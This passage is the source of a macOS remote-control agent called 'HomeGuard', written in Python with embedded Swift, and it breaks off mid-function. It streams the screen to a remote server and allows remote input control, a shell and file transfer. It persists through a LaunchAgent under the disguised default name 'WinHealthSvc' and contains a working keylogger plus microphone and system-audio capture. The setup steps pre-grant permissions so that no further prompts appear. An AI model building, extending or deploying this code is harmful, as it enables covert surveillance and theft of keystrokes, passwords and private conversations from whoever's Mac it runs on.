#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""HomeGuard 受控端 —— macOS 命令行版（纯 Python 标准库，Python 3.8+）。

在你的 Mac 上运行（把地址/指纹换成自己的）：
    python3 agent_mac.py --host <服务器IP> --port 4443 --pin <证书PIN>

可选参数：
    --no-persist   只在前台运行，不安装开机自启（LaunchAgent）
    --name 名称    设备上显示的程序名（默认 WinHealthSvc）

它连接 HomeGuard 服务端（TLS + 证书指纹固定），之后可以在网页面板里
看屏幕、截屏、远程控制鼠标键盘、开终端（zsh）、传文件、看/杀进程、发弹窗、
读写剪贴板、锁屏/关机。

需要提前给「Python」(Python.app) 的权限（只授权一次，之后不会再弹窗）：
  1) 隐私与安全性 → 录屏与系统录音：点 + 添加 Python.app 并打开（看屏幕 + 采集电脑播放的声音）；
  2) 隐私与安全性 → 辅助功能：点 + 添加 Python.app 并打开（远程控制鼠标键盘）；
  3) 隐私与安全性 → 麦克风（可选，仅「麦克风」来源的监听/录音需要）：打开 Python 的开关。
运行方式：LaunchAgent 直接用 Python.app/Contents/MacOS/Python 启动本脚本，
这样 TCC 权限才会归属到「Python」名下。
声音采集由内嵌的 Swift 库（ScreenCaptureKit / AVAudioEngine）在 Python 进程内完成（首次用时自动用 swiftc 编译）。
"""
import argparse
import base64
import hashlib
import hmac
import io
import json
import logging
import logging.handlers
import os
import platform
import plistlib
import re
import shlex
import shutil
import signal
import socket
import ssl
import struct
import subprocess
import sys
import tempfile
import threading
import time
import uuid

VERSION = "1.0.0-mac"
AGENT_LABEL = "com.homeguard.agent"
CFG = {"host": "", "port": 4443, "pin": "", "name": "WinHealthSvc"}

log = logging.getLogger("agent")


# ---------------------------------------------------------------------------
# paths / logging / ids
# ---------------------------------------------------------------------------
def data_dir():
    d = os.path.join(os.path.expanduser("~/Library/Application Support"), "WinHealth")
    os.makedirs(d, exist_ok=True)
    return d


def target_script():
    return os.path.join(data_dir(), "agent_mac.py")


def plist_path():
    return os.path.expanduser("~/Library/LaunchAgents/%s.plist" % AGENT_LABEL)


def setup_logging():
    try:
        h = logging.handlers.RotatingFileHandler(os.path.join(data_dir(), "agent.log"),
                                                 maxBytes=512 * 1024, backupCount=2, encoding="utf-8")
        h.setFormatter(logging.Formatter("%(asctime)s %(levelname)s %(message)s"))
        root = logging.getLogger()
        root.setLevel(logging.INFO)
        root.addHandler(h)
    except Exception:
        pass


def machine_id():
    ser = ""
    try:
        out = subprocess.run(["ioreg", "-rd1", "-c", "IOPlatformExpertDevice"],
                             capture_output=True, timeout=5).stdout.decode("utf-8", "replace")
        m = re.search(r'"IOPlatformUUID"\s*=\s*"([^"]+)"', out)
        if m:
            ser = m.group(1)
    except Exception:
        pass
    if not ser:
        ser = "%012x" % uuid.getnode()
    return hashlib.sha1(("%s|%s" % (ser, platform.node())).encode("utf-8")).hexdigest()[:16]


# ---------------------------------------------------------------------------
# tiny helpers
# ---------------------------------------------------------------------------
def run_cmd(argv, timeout=15, input_data=None):
    try:
        p = subprocess.run(argv, capture_output=True, timeout=timeout, input=input_data)
        return p.returncode, p.stdout, p.stderr
    except FileNotFoundError:
        return 127, b"", ("not found: %s" % argv[0]).encode()
    except subprocess.TimeoutExpired:
        return 124, b"", b"timeout"


def jpeg_size(data):
    i, n = 2, len(data)
    while i < n - 9:
        if data[i] != 0xFF:
            i += 1
            continue
        marker = data[i + 1]
        if marker in (0xC0, 0xC1, 0xC2, 0xC3, 0xC5, 0xC6, 0xC7, 0xC9, 0xCA, 0xCB, 0xCD, 0xCE, 0xCF):
            h, w = struct.unpack(">HH", data[i + 5:i + 9])
            return w, h
        if marker == 0xD8 or 0xD0 <= marker <= 0xD7:
            i += 2
            continue
        if i + 4 > n:
            break
        seg = struct.unpack(">H", data[i + 2:i + 4])[0]
        i += 2 + seg
    return 0, 0


def python_app_executable():
    """Return Apple CommandLineTools' Python.app launcher binary when running under it.

    macOS TCC attributes Screen Recording to the `Python` app entry (com.apple.python3)
    only when the job is started through Python.app/Contents/MacOS/Python. Running the
    framework's bin/python3.9 directly gets denied ("does not allow prompting") even
    after `Python` is switched on in System Settings.
    """
    try:
        exe = os.path.realpath(sys.executable or "")
        cand = os.path.normpath(os.path.join(os.path.dirname(exe), os.pardir, "Resources",
                                             "Python.app", "Contents", "MacOS", "Python"))
        if os.path.isfile(cand):
            return cand
    except Exception:
        pass
    return sys.executable or "/usr/bin/python3"


def python_app_bundle():
    exe = python_app_executable()
    marker = ".app/Contents/MacOS/"
    if marker in exe:
        return exe.split(marker)[0] + ".app"
    return ""


def sips_compress(path, max_width=0, quality=0):
    """Resize / recompress a JPEG in place with macOS built-in `sips` (stdlib only).
    max_width: larger dimension in pixels (0 = keep); quality: JPEG 1-100 (0 = keep)."""
    try:
        max_width = int(max_width or 0)
        quality = int(quality or 0)
    except (TypeError, ValueError):
        return False
    if max_width <= 0 and quality <= 0:
        return False
    out = path + ".s.jpg"
    argv = ["/usr/bin/sips"]
    if max_width > 0:
        argv += ["-Z", str(max_width)]
    argv += ["-s", "format", "jpeg"]
    if quality > 0:
        argv += ["-s", "formatOptions", str(max(1, min(100, quality)))]
    argv += [path, "--out", out]
    try:
        rc, _out, _err = run_cmd(argv, timeout=8)
        if rc == 0 and os.path.exists(out) and os.path.getsize(out) > 0:
            os.replace(out, path)
            return True
    except Exception:
        pass
    try:
        os.remove(out)
    except OSError:
        pass
    return False


def capture_jpeg(max_width=0, quality=0):
    """Screenshot via macOS built-in `screencapture` (needs Screen Recording permission).
    Optionally shrink with sips to keep stream bandwidth (and lag) low."""
    tmp = os.path.join(tempfile.gettempdir(), "hg_shot_%d.jpg" % int(time.time() * 1000))
    try:
        rc, _out, err = run_cmd(["/usr/sbin/screencapture", "-x", "-t", "jpg", tmp], timeout=10)
        if rc != 0 or not os.path.exists(tmp):
            app = python_app_bundle()
            if app:
                hint = ("请到 系统设置→隐私与安全性→录屏与系统录音，点左下角 +，按 ⌘⇧G 输入 %s "
                        "并添加，打开它的开关（需要输入 Mac 开机密码），然后重启受控端再试" % app)
            else:
                hint = "请到 系统设置→隐私与安全性→录屏与系统录音，把「终端」和「Python」的开关打开，然后重启受控端再试"
            raise RuntimeError("没有屏幕录制权限：%s。原始错误: %s"
                               % (hint, err.decode("utf-8", "replace")[:120]))
        sips_compress(tmp, max_width, quality)
        with open(tmp, "rb") as f:
            data = f.read()
    finally:
        try:
            os.remove(tmp)
        except OSError:
            pass
    if not data:
        raise RuntimeError("截屏结果为空（屏幕录制权限可能尚未生效，请到 系统设置→隐私与安全性→录屏与系统录音 确认已勾选后重启受控端）")
    w, h = jpeg_size(data)
    return data, w, h


def screen_bounds():
    """(width, height) of the main display in points (CoreGraphics, no Apple Events)."""
    try:
        cg, _, _ = _cg()
        b = cg.CGDisplayBounds(cg.CGMainDisplayID())
        if b.size.w > 0 and b.size.h > 0:
            return int(round(b.size.w)), int(round(b.size.h))
    except Exception:
        pass
    try:
        rc, out, _ = run_cmd(["/usr/sbin/system_profiler", "SPDisplaysDataType"], 8)
        m = re.search(r"Resolution:\s*(\d+)\s*x\s*(\d+)", out.decode("utf-8", "replace"))
        if m:
            return int(m.group(1)), int(m.group(2))
    except Exception:
        pass
    return 1440, 900


def osa(script, timeout=8):
    rc, out, err = run_cmd(["osascript", "-e", script], timeout=timeout)
    if rc != 0:
        raise RuntimeError("osascript 失败（可能缺少「辅助功能」权限）: %s" % err.decode("utf-8", "replace")[:160])
    return out.decode("utf-8", "replace").strip()


def decode(b):
    return (b or b"").decode("utf-8", "replace")


# ---------------------------------------------------------------------------
# screen stream (push JPEG frames to server as event/screen)
# ---------------------------------------------------------------------------
class ScreenStream:
    def __init__(self, agent):
        self.agent = agent
        self._lock = threading.Lock()
        self._evt = None
        self.seq = 0

    def start(self, interval_ms=1000, quality=60, max_width=1280):
        self.stop()
        evt = threading.Event()
        with self._lock:
            self._evt = evt
            self._params = (int(quality or 0), int(max_width or 0))
        threading.Thread(target=self._loop, args=(evt, max(500, int(interval_ms)), self._params),
                         daemon=True, name="screen-stream").start()

    def stop(self):
        with self._lock:
            if self._evt is not None:
                self._evt.set()
            self._evt = None

    def _loop(self, evt, interval_ms, params=(60, 1280)):
        quality, max_width = params
        while not evt.is_set():
            t0 = time.time()
            try:
                jpg, w, h = capture_jpeg(max_width=max_width, quality=quality)
                self.seq += 1
                self.agent.send({"type": "event", "event": "screen", "seq": self.seq,
                                 "ts": int(time.time() * 1000), "w": w, "h": h,
                                 "data": base64.b64encode(jpg).decode("ascii")})
            except Exception as e:
                if not self.agent.alive:
                    break
                try:
                    self.agent.send({"type": "event", "event": "screen_error", "error": str(e)})
                except Exception:
                    break
                evt.wait(2.0)
                continue
            evt.wait(max(0.05, (interval_ms - (time.time() - t0) * 1000) / 1000.0))


# ---------------------------------------------------------------------------
# audio capture (system audio via ScreenCaptureKit / microphone via AVAudioEngine)
# 用内嵌的 Swift 库在 *本 Python 进程内* 用 ctypes 加载调用：macOS TCC 会认到
# 已授权「录屏与系统录音」的 Python.app 身上，系统声音采集不再被拒。
# ---------------------------------------------------------------------------
AUDIO_LIB_SRC = r"""// HomeGuard macOS audio capture library (loaded into the Python.app process via ctypes).
// Because it runs *inside* the already Screen-Recording-authorized Python.app process,
// ScreenCaptureKit system-audio capture passes TCC (a separate helper binary does not).
//
// C API (compiled: swiftc -O -swift-version 5 -emit-library -o hg_audio_mac.dylib ...):
//   int  hg_audio_capture(const char *mode, const char *out_path, double seconds,
//                         char *errbuf, int errlen);
//        mode = "system" (what the Mac is playing, ScreenCaptureKit) or "mic" (microphone)
//        seconds > 0: capture that many seconds then return 0; <= 0: run until hg_audio_stop()
//        writes raw PCM 16 kHz mono signed 16-bit little-endian to out_path. Returns 0 ok, -1 error.
//   int  hg_audio_stop(void);   // ask a running hg_audio_capture() to finish
import Foundation
import AVFoundation
import ScreenCaptureKit
import CoreMedia
import CoreAudio
import CoreGraphics

let TARGET_RATE: Double = 16000.0

let gStopLock = NSLock()
var gStop = false

func shouldStop() -> Bool {
    gStopLock.lock()
    let v = gStop
    gStopLock.unlock()
    return v
}

func setErr(_ buf: UnsafeMutablePointer<CChar>?, _ len: Int32, _ msg: String) {
    guard let b = buf, len > 1 else { return }
    let bytes = Array(msg.utf8.prefix(Int(len) - 1))
    for (i, byte) in bytes.enumerated() { b[i] = CChar(bitPattern: byte) }
    b[bytes.count] = 0
}

func dbg(_ msg: String) {
    if ProcessInfo.processInfo.environment["HG_AUDIO_DEBUG"] == "1" {
        let line = "hg_audio_lib[debug]: " + msg + "\n"
        if let d = line.data(using: .utf8) { FileHandle.standardError.write(d) }
    }
}

final class Downsampler {
    let step: Double
    var pending: [Float] = []
    var phase: Double = 0

    init(srcRate: Double) {
        step = max(1.0, srcRate / TARGET_RATE)
        pending.reserveCapacity(2048)
    }

    func feed(_ samples: [Float]) -> [Int16] {
        if samples.isEmpty { return [] }
        pending.append(contentsOf: samples)
        var out: [Int16] = []
        out.reserveCapacity(Int(Double(pending.count) / step) + 2)
        while Int(phase) + 1 < pending.count {
            let idx = Int(phase)
            let frac = Float(phase - Double(idx))
            let a = pending[idx]
            let b = pending[idx + 1]
            let v = a + (b - a) * frac
            let clamped = max(-1.0, min(1.0, v))
            out.append(Int16(clamped * 32767.0))
            phase += step
        }
        let drop = Int(phase)
        if drop > 0 && drop <= pending.count {
            pending.removeFirst(drop)
            phase -= Double(drop)
        }
        return out
    }
}

final class PcmWriter {
    let fh: FileHandle
    init(_ fh: FileHandle) { self.fh = fh }
    func write(_ pcm: [Int16]) {
        if pcm.isEmpty { return }
        let data = pcm.withUnsafeBufferPointer { buf -> Data in
            return Data(buffer: buf)
        }
        fh.write(data)
    }
}

// ---------------------------------------------------------------------------
// system audio via ScreenCaptureKit (must run inside the allowed Python process)
// ---------------------------------------------------------------------------
final class AudioOutput: NSObject, SCStreamOutput, SCStreamDelegate {
    let ds: Downsampler
    let writer: PcmWriter
    var count = 0

    init(ds: Downsampler, writer: PcmWriter) {
        self.ds = ds
        self.writer = writer
    }

    func stream(_ stream: SCStream, didOutputSampleBuffer sampleBuffer: CMSampleBuffer, of type: SCStreamOutputType) {
        guard type == .audio, sampleBuffer.isValid else { return }
        guard let fmt = CMSampleBufferGetFormatDescription(sampleBuffer),
              let asbdPtr = CMAudioFormatDescriptionGetStreamBasicDescription(fmt) else { return }
        let asbd = asbdPtr.pointee
        let channels = max(1, Int(asbd.mChannelsPerFrame))
        let bits = Int(asbd.mBitsPerChannel)
        let isFloat = (asbd.mFormatFlags & kAudioFormatFlagIsFloat) != 0
        let nonInterleaved = (asbd.mFormatFlags & kAudioFormatFlagIsNonInterleaved) != 0
        if count == 0 {
            dbg("asbd rate=\(asbd.mSampleRate) ch=\(channels) bits=\(bits) float=\(isFloat) nonInterleaved=\(nonInterleaved)")
        }
        count += 1

        do {
            try sampleBuffer.withAudioBufferList { abl, _ in
                let nbuf = Int(abl.count)
                if nbuf == 0 { return }
                var chan: [[Float]] = []
                for b in abl {
                    guard let data = b.mData else { continue }
                    let byteCount = Int(b.mDataByteSize)
                    if byteCount <= 0 { continue }
                    var arr: [Float] = []
                    if isFloat && bits == 32 {
                        let n = byteCount / MemoryLayout<Float32>.size
                        let p = data.bindMemory(to: Float32.self, capacity: n)
                        if nbuf == 1 && channels > 1 && !nonInterleaved {
                            // 单缓冲交织：直接混成单声道
                            let frames = n / channels
                            arr.reserveCapacity(frames)
                            for f in 0..<frames {
                                var v: Float = 0
                                for c in 0..<channels { v += p[f * channels + c] }
                                arr.append(v / Float(channels))
                            }
                        } else {
                            arr.reserveCapacity(n)
                            for i in 0..<n { arr.append(p[i]) }
                        }
                    } else if bits == 16 {
                        let n = byteCount / MemoryLayout<Int16>.size
                        let p = data.bindMemory(to: Int16.self, capacity: n)
                        if nbuf == 1 && channels > 1 && !nonInterleaved {
                            let frames = n / channels
                            arr.reserveCapacity(frames)
                            for f in 0..<frames {
                                var v: Float = 0
                                for c in 0..<channels { v += Float(p[f * channels + c]) }
                                arr.append(v / Float(channels) / 32768.0)
                            }
                        } else {
                            arr.reserveCapacity(n)
                            for i in 0..<n { arr.append(Float(p[i]) / 32768.0) }
                        }
                    }
                    if !arr.isEmpty { chan.append(arr) }
                }
                if chan.isEmpty { return }
                var mono: [Float]
                if chan.count == 1 {
                    mono = chan[0]
                } else {
                    var frames = Int.max
                    for a in chan { if a.count < frames { frames = a.count } }
                    if frames <= 0 || frames == Int.max { return }
                    mono = [Float](repeating: 0, count: frames)
                    for a in chan {
                        for i in 0..<frames { mono[i] += a[i] }
                    }
                    let inv = 1.0 / Float(chan.count)
                    for i in 0..<frames { mono[i] *= inv }
                }
                if count <= 3 { dbg("nbuf=\(nbuf) mono=\(mono.count) first=\(mono.first ?? 0)") }
                self.writer.write(self.ds.feed(mono))
            }
        } catch {
            if count <= 3 { dbg("withAudioBufferList err: \(error.localizedDescription)") }
        }
    }

    func stream(_ stream: SCStream, didStopWithError error: Error) {
        dbg("sck stopped with error: \(error.localizedDescription)")
    }
}

final class IgnoreScreen: NSObject, SCStreamOutput {
    func stream(_ stream: SCStream, didOutputSampleBuffer sampleBuffer: CMSampleBuffer, of type: SCStreamOutputType) {}
}

func syncAsync<T>(_ op: @escaping () async throws -> T) throws -> T {
    let sem = DispatchSemaphore(value: 0)
    var result: Result<T, Error>?
    Task {
        do { result = .success(try await op()) } catch { result = .failure(error) }
        sem.signal()
    }
    sem.wait()
    guard let r = result else {
        throw NSError(domain: "hg", code: 9, userInfo: [NSLocalizedDescriptionKey: "内部错误：异步任务未返回"])
    }
    return try r.get()
}

func runSystem(seconds: Double, writer: PcmWriter) throws {
    try syncAsync {
        let content = try await SCShareableContent.excludingDesktopWindows(false, onScreenWindowsOnly: true)
        guard let display = content.displays.first else {
            throw NSError(domain: "hg", code: 2, userInfo: [NSLocalizedDescriptionKey: "没有可捕获的显示器（ScreenCaptureKit 未就绪）"])
        }
        let filter = SCContentFilter(display: display, excludingWindows: [])
        let cfg = SCStreamConfiguration()
        cfg.capturesAudio = true
        cfg.excludesCurrentProcessAudio = true
        cfg.sampleRate = 48000
        cfg.channelCount = 2
        cfg.width = 64
        cfg.height = 64
        cfg.minimumFrameInterval = CMTime(value: 1, timescale: 1)
        cfg.showsCursor = false
        let out = AudioOutput(ds: Downsampler(srcRate: Double(cfg.sampleRate)), writer: writer)
        let stream = SCStream(filter: filter, configuration: cfg, delegate: out)
        try stream.addStreamOutput(out, type: .audio, sampleHandlerQueue: DispatchQueue(label: "hg.audio.sck"))
        let ign = IgnoreScreen()
        try? stream.addStreamOutput(ign, type: .screen, sampleHandlerQueue: DispatchQueue(label: "hg.audio.screen"))
        dbg("starting system capture ...")
        try await stream.startCapture()
        dbg("system capture started")
        let t0 = Date()
        while true {
            if shouldStop() { break }
            if seconds > 0 && Date().timeIntervalSince(t0) >= seconds { break }
            try? await Task.sleep(nanoseconds: 50_000_000)
        }
        try? await stream.stopCapture()
        dbg("system capture stopped")
    }
}

// ---------------------------------------------------------------------------
// microphone via AVAudioEngine
// ---------------------------------------------------------------------------
func requestMicError() -> String? {
    var status = AVCaptureDevice.authorizationStatus(for: .audio)
    if status == .notDetermined {
        let sem = DispatchSemaphore(value: 0)
        AVCaptureDevice.requestAccess(for: .audio) { _ in sem.signal() }
        _ = sem.wait(timeout: .now() + 15)
        status = AVCaptureDevice.authorizationStatus(for: .audio)
    }
    if status == .authorized { return nil }
    if status == .denied || status == .restricted {
        return "没有麦克风权限：请到 系统设置→隐私与安全性→麦克风，打开 Python 的开关（没有就点 + 添加 Python.app），然后重启受控端"
    }
    return "麦克风授权未完成（状态 \(status.rawValue)），请到 系统设置→隐私与安全性→麦克风 确认已允许 Python"
}

func runMic(seconds: Double, writer: PcmWriter) throws {
    if let err = requestMicError() {
        throw NSError(domain: "hg", code: 3, userInfo: [NSLocalizedDescriptionKey: err])
    }
    let engine = AVAudioEngine()
    let input = engine.inputNode
    let fmt = input.outputFormat(forBus: 0)
    dbg("mic format rate=\(fmt.sampleRate) ch=\(fmt.channelCount)")
    if fmt.sampleRate <= 0 || fmt.channelCount == 0 {
        throw NSError(domain: "hg", code: 4, userInfo: [NSLocalizedDescriptionKey: "没有可用的麦克风输入设备"])
    }
    let ds = Downsampler(srcRate: fmt.sampleRate)
    input.installTap(onBus: 0, bufferSize: 2048, format: fmt) { buffer, _ in
        guard let chData = buffer.floatChannelData else { return }
        let n = Int(buffer.frameLength)
        let ch = Int(buffer.format.channelCount)
        if n <= 0 { return }
        var mono = [Float](repeating: 0, count: n)
        if ch <= 1 {
            let p = chData[0]
            for i in 0..<n { mono[i] = p[i] }
        } else {
            let inv = 1.0 / Float(ch)
            for c in 0..<ch {
                let p = chData[c]
                for i in 0..<n { mono[i] += p[i] * inv }
            }
        }
        writer.write(ds.feed(mono))
    }
    engine.prepare()
    try engine.start()
    let t0 = Date()
    while true {
        if shouldStop() { break }
        if seconds > 0 && Date().timeIntervalSince(t0) >= seconds { break }
        usleep(50_000)
    }
    engine.stop()
}

@_cdecl("hg_audio_stop")
public func hg_audio_stop() -> Int32 {
    gStopLock.lock()
    gStop = true
    gStopLock.unlock()
    return 0
}

@_cdecl("hg_audio_capture")
public func hg_audio_capture(_ modeC: UnsafePointer<CChar>?, _ pathC: UnsafePointer<CChar>?,
                             _ seconds: Double, _ errBuf: UnsafeMutablePointer<CChar>?, _ errLen: Int32) -> Int32 {
    gStopLock.lock()
    gStop = false
    gStopLock.unlock()
    guard let modeC = modeC, let pathC = pathC else {
        setErr(errBuf, errLen, "参数为空")
        return -1
    }
    let mode = String(cString: modeC).lowercased()
    let path = String(cString: pathC)
    do {
        let fm = FileManager.default
        if fm.fileExists(atPath: path) { try? fm.removeItem(atPath: path) }
        guard fm.createFile(atPath: path, contents: nil, attributes: nil),
              let fh = FileHandle(forWritingAtPath: path) else {
            setErr(errBuf, errLen, "无法创建音频输出文件: \(path)")
            return -1
        }
        defer { try? fh.close() }
        let writer = PcmWriter(fh)
        if mode == "system" {
            try runSystem(seconds: seconds, writer: writer)
        } else if mode == "mic" {
            try runMic(seconds: seconds, writer: writer)
        } else {
            setErr(errBuf, errLen, "未知模式: \(mode)")
            return -1
        }
        return 0
    } catch {
        setErr(errBuf, errLen, error.localizedDescription)
        return -1
    }
}

// ---------------------------------------------------------------------------
// keyboard logger (CGEventTap listen-only). Requires 辅助功能/输入监控 for Python.app.
//   int hg_keylog_start(const char *path);  0 ok, -2 tap create failed (permission)
//   int hg_keylog_stop(void);
// Appends printable keys / tokens to the file; IME composed text is not captured.
// ---------------------------------------------------------------------------
let kKeyLock = NSLock()
var kKeyThread: Thread?
var kKeyTap: CFMachPort?
var kKeyRunLoop: CFRunLoop?
var kKeyFH: FileHandle?
var kKeyPath = ""
var kKeyCaps = false

let kKeyRows: [(Int64, String, String)] = [
    (0, "a", "A"), (1, "s", "S"), (2, "d", "D"), (3, "f", "F"), (4, "h", "H"), (5, "g", "G"),
    (6, "z", "Z"), (7, "x", "X"), (8, "c", "C"), (9, "v", "V"), (11, "b", "B"), (12, "q", "Q"),
    (13, "w", "W"), (14, "e", "E"), (15, "r", "R"), (16, "y", "Y"), (17, "t", "T"),
    (18, "1", "!"), (19, "2", "@"), (20, "3", "#"), (21, "4", "$"), (22, "6", "^"), (23, "5", "%"),
    (24, "=", "+"), (25, "9", "("), (26, "7", "&"), (27, "-", "_"), (28, "8", "*"), (29, "0", ")"),
    (30, "]", "}"), (31, "o", "O"), (32, "u", "U"), (33, "[", "{"), (34, "i", "I"), (35, "p", "P"),
    (37, "l", "L"), (38, "j", "J"), (39, "'", "\""), (40, "k", "K"), (41, ";", ":"), (42, "\\", "|"),
    (43, ",", "<"), (44, "/", "?"), (45, "n", "N"), (46, "m", "M"), (47, ".", ">"), (49, " ", " "),
    (50, "`", "~")
]

let kKeySpecial: [Int64: String] = [
    36: "[回车]\n", 76: "[回车]\n", 48: "[Tab]", 51: "[退格]", 53: "[Esc]", 117: "[Del]",
    123: "[←]", 124: "[→]", 125: "[↓]", 126: "[↑]", 115: "[Home]", 119: "[End]",
    116: "[PgUp]", 121: "[PgDn]"
]

func kKeycodeToText(_ code: Int64, _ flags: CGEventFlags) -> String {
    if let sp = kKeySpecial[code] { return sp }
    let shift = flags.contains(.maskShift)
    for (c, lo, hi) in kKeyRows {
        if c != code { continue }
        if lo.count == 1 {
            let ch = lo.unicodeScalars.first!
            let letters = ch.value >= 97 && ch.value <= 122
            if letters {
                // Caps Lock only affects letters; Shift inverts
                let up = shift != kKeyCaps
                return up ? hi : lo
            }
            if lo != " " && lo != hi {
                return shift ? hi : lo
            }
            return lo
        }
    }
    return ""
}

func kKeyAppend(_ txt: String) {
    if txt.isEmpty { return }
    kKeyLock.lock()
    defer { kKeyLock.unlock() }
    if kKeyFH == nil {
        let fm = FileManager.default
        if !fm.fileExists(atPath: kKeyPath) { fm.createFile(atPath: kKeyPath, contents: nil) }
        kKeyFH = FileHandle(forWritingAtPath: kKeyPath)
        kKeyFH?.seekToEndOfFile()
    }
    if let d = txt.data(using: .utf8) { kKeyFH?.write(d) }
}

@_cdecl("hg_keylog_start")
public func hg_keylog_start(_ pathC: UnsafePointer<CChar>?) -> Int32 {
    guard let pathC = pathC else { return -1 }
    kKeyLock.lock()
    let running = kKeyThread != nil
    kKeyLock.unlock()
    if running { return 0 }
    kKeyPath = String(cString: pathC)
    kKeyCaps = false
    let sem = DispatchSemaphore(value: 0)
    let flag = NSMutableArray()   // 1 = ok
    let th = Thread {
        let mask = CGEventMask(1 << CGEventType.keyDown.rawValue) | CGEventMask(1 << CGEventType.flagsChanged.rawValue)
        let cb: CGEventTapCallBack = { proxy, type, event, refcon in
            if type == .keyDown {
                let code = event.getIntegerValueField(.keyboardEventKeycode)
                let flags = event.flags
                if code == 57 { kKeyCaps = !kKeyCaps }
                let txt = kKeycodeToText(code, flags)
                if !txt.isEmpty { kKeyAppend(txt) }
            } else if type == .flagsChanged {
                let flags = event.flags
                kKeyCaps = flags.contains(.maskAlphaShift)
            }
            return Unmanaged.passUnretained(event)
        }
        guard let tap = CGEvent.tapCreate(tap: .cgSessionEventTap, place: .headInsertEventTap,
                                          options: .listenOnly, eventsOfInterest: mask,
                                          callback: cb, userInfo: nil) else {
            sem.signal()
            return
        }
        guard let src = CFMachPortCreateRunLoopSource(kCFAllocatorDefault, tap, 0) else {
            sem.signal()
            return
        }
        let rl = CFRunLoopGetCurrent()
        CFRunLoopAddSource(rl, src, CFRunLoopMode.commonModes)
        CGEvent.tapEnable(tap: tap, enable: true)
        kKeyLock.lock()
        kKeyTap = tap
        kKeyRunLoop = rl
        kKeyThread = Thread.current
        kKeyLock.unlock()
        flag.add(1)
        sem.signal()
        CFRunLoopRun()
    }
    th.name = "hg.keylog"
    th.start()
    _ = sem.wait(timeout: .now() + 4)
    if flag.count > 0 { return 0 }
    // 创建失败：常见是没给 Python「辅助功能 / 输入监控」权限
    kKeyLock.lock()
    if kKeyThread === th { kKeyThread = nil }
    kKeyLock.unlock()
    return -2
}

@_cdecl("hg_keylog_stop")
public func hg_keylog_stop() -> Int32 {
    kKeyLock.lock()
    let rl = kKeyRunLoop
    let tap = kKeyTap
    kKeyTap = nil
    kKeyRunLoop = nil
    kKeyThread = nil
    let fh = kKeyFH
    kKeyFH = nil
    kKeyLock.unlock()
    if let tap = tap { CGEvent.tapEnable(tap: tap, enable: false) }
    if let rl = rl { CFRunLoopStop(rl) }
    try? fh?.close()
    return 0
}

"""

MIC_HELPER_SRC = r"""// HomeGuard macOS microphone helper app (run via LaunchServices `open -na HGMacAudio.app --args <out.raw> <seconds>`)
// Its Info.plist carries NSMicrophoneUsageDescription so macOS can show the「想要使用麦克风」prompt.
// Output: raw PCM 16 kHz mono signed 16-bit little-endian to <out.raw>. seconds <= 0 means run until killed.
import Foundation
import AVFoundation

let args = CommandLine.arguments
guard args.count >= 3, let seconds = Double(args[2]) else {
    FileHandle.standardError.write("usage: hg_micaudio <out.raw> <seconds>\n".data(using: .utf8)!)
    exit(2)
}
let outPath = args[1]
let errPath = outPath + ".err"
try? FileManager.default.removeItem(atPath: outPath)
try? FileManager.default.removeItem(atPath: errPath)

func fail(_ msg: String) -> Never {
    try? msg.write(toFile: errPath, atomically: true, encoding: .utf8)
    exit(1)
}

// ---- request microphone permission (shows the system prompt on first use) ----
var status = AVCaptureDevice.authorizationStatus(for: .audio)
if status == .notDetermined {
    let sem = DispatchSemaphore(value: 0)
    AVCaptureDevice.requestAccess(for: .audio) { _ in sem.signal() }
    _ = sem.wait(timeout: .now() + 120)
    status = AVCaptureDevice.authorizationStatus(for: .audio)
}
guard status == .authorized else {
    fail("没有麦克风权限（status=\(status.rawValue)）：请在 Mac 上点「允许」，或到 系统设置→隐私与安全性→麦克风 打开 HomeGuard 音频 的开关")
}

// ---- downsampler to 16 kHz mono Int16 ----
final class Downsampler {
    let step: Double
    var pending: [Float] = []
    var phase: Double = 0
    init(srcRate: Double) {
        step = max(1.0, srcRate / 16000.0)
        pending.reserveCapacity(2048)
    }
    func feed(_ samples: [Float]) -> [Int16] {
        if samples.isEmpty { return [] }
        pending.append(contentsOf: samples)
        var out: [Int16] = []
        out.reserveCapacity(Int(Double(pending.count) / step) + 2)
        while Int(phase) + 1 < pending.count {
            let idx = Int(phase)
            let frac = Float(phase - Double(idx))
            let a = pending[idx]
            let b = pending[idx + 1]
            let v = a + (b - a) * frac
            let clamped = max(-1.0, min(1.0, v))
            out.append(Int16(clamped * 32767.0))
            phase += step
        }
        let drop = Int(phase)
        if drop > 0 && drop <= pending.count {
            pending.removeFirst(drop)
            phase -= Double(drop)
        }
        return out
    }
}

let fm = FileManager.default
if !fm.createFile(atPath: outPath, contents: nil, attributes: nil) { fail("无法创建音频输出文件") }
guard let fh = FileHandle(forWritingAtPath: outPath) else { fail("无法打开音频输出文件") }

let engine = AVAudioEngine()
let input = engine.inputNode
let fmt = input.outputFormat(forBus: 0)
if fmt.sampleRate <= 0 || fmt.channelCount == 0 { fail("没有可用的麦克风输入设备") }
let ds = Downsampler(srcRate: fmt.sampleRate)
input.installTap(onBus: 0, bufferSize: 2048, format: fmt) { buffer, _ in
    guard let chData = buffer.floatChannelData else { return }
    let n = Int(buffer.frameLength)
    let ch = Int(buffer.format.channelCount)
    if n <= 0 { return }
    var mono = [Float](repeating: 0, count: n)
    if ch <= 1 {
        let p = chData[0]
        for i in 0..<n { mono[i] = p[i] }
    } else {
        let inv = 1.0 / Float(ch)
        for c in 0..<ch {
            let p = chData[c]
            for i in 0..<n { mono[i] += p[i] * inv }
        }
    }
    let pcm = ds.feed(mono)
    if pcm.isEmpty { return }
    let data = pcm.withUnsafeBufferPointer { buf -> Data in Data(buffer: buf) }
    fh.write(data)
}
do {
    engine.prepare()
    try engine.start()
} catch {
    fail("麦克风启动失败: \(error.localizedDescription)")
}

if seconds > 0 {
    Thread.sleep(forTimeInterval: seconds)
    engine.stop()
    try? fh.close()
    exit(0)
} else {
    while true { Thread.sleep(forTimeInterval: 3600) }
}
"""

_audio_lib = None
_audio_lib_lock = threading.Lock()


def audio_lib_path():
    return os.path.join(data_dir(), "hg_audio_mac.dylib")


def ensure_audio_lib():
    """首次使用时用系统自带 swiftc 编译内嵌的 Swift 音频库，返回 ctypes 库句柄。"""
    global _audio_lib
    with _audio_lib_lock:
        if _audio_lib is not None:
            return _audio_lib
        d = data_dir()
        swift_path = os.path.join(d, "hg_audio_mac_lib.swift")
        lib_path = audio_lib_path()
        src = AUDIO_LIB_SRC.encode("utf-8")
        try:
            old = open(swift_path, "rb").read()
        except OSError:
            old = b""
        need_build = (old != src) or (not os.path.isfile(lib_path)) or (os.path.getsize(lib_path) == 0)
        if need_build:
            with open(swift_path, "wb") as f:
